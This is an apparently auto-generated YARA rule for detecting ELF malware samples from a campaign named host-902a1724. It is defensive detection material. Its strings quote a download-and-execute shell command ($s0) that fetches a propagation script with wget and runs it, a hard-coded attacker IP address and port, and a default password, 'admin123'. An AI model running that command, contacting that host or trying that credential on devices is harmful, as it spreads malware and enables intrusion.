rule Sightlines_host_902a1724_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign host-902a1724"
        date = "2026-12-24"
        campaign = "host-902a1724"
        family = ""
        hash = "08f52b62f329545d1895e232371054f46c55fbe7e6185718cbae457088fa59b2"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/host-902a1724.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "cd /tmp; (wget -qO p.sh %s/propagate.sh || busybox wget -qO p.sh %s/propagate.sh); sh p.sh >/dev/nul" ascii
        $s1 = "Required key not available" ascii
        $s2 = "Key was rejected by service" ascii
        $s3 = "http://64.177.208.48:8080" ascii
        $s4 = "clang version 22.1.8" ascii
        $s5 = "Key has been revoked" ascii
        $s6 = "Linker: LLD 22.1.8" ascii
        $s7 = "Key has expired" ascii
        $s8 = ".eh_frame_hdr" ascii
        $s9 = "admin123" ascii
        $s10 = ".comment" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 10 of them
}
